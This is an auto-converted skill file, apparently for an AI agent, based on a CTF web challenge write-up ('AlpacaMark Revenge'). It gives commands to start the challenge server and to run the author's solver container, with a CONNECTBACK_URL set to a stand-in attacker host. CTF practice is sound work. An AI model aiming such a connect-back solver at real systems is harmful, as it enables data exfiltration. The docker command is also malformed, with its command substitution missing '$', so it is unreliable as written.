---
id: challenge-alpacamark-revenge-d03681
name: AlpacaMark Revenge
description: :alpaca: -> 🦙 Note: This is a fixed challenge of AlpacaMark in Round 11.
category: web
triggers: [alpacamark revenge, general, my ctf challenges, alpacamark, revenge]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-3b4de396653b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# AlpacaMark Revenge

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-3b4de396653b.json` (`TECH-0AE47B92538BFBB3`)
**Source validation:** `imported`

## When to use

- AlpacaMark Revenge
- general
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Placeholders to review

`BOT_BASE_URL`, `CONNECTBACK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
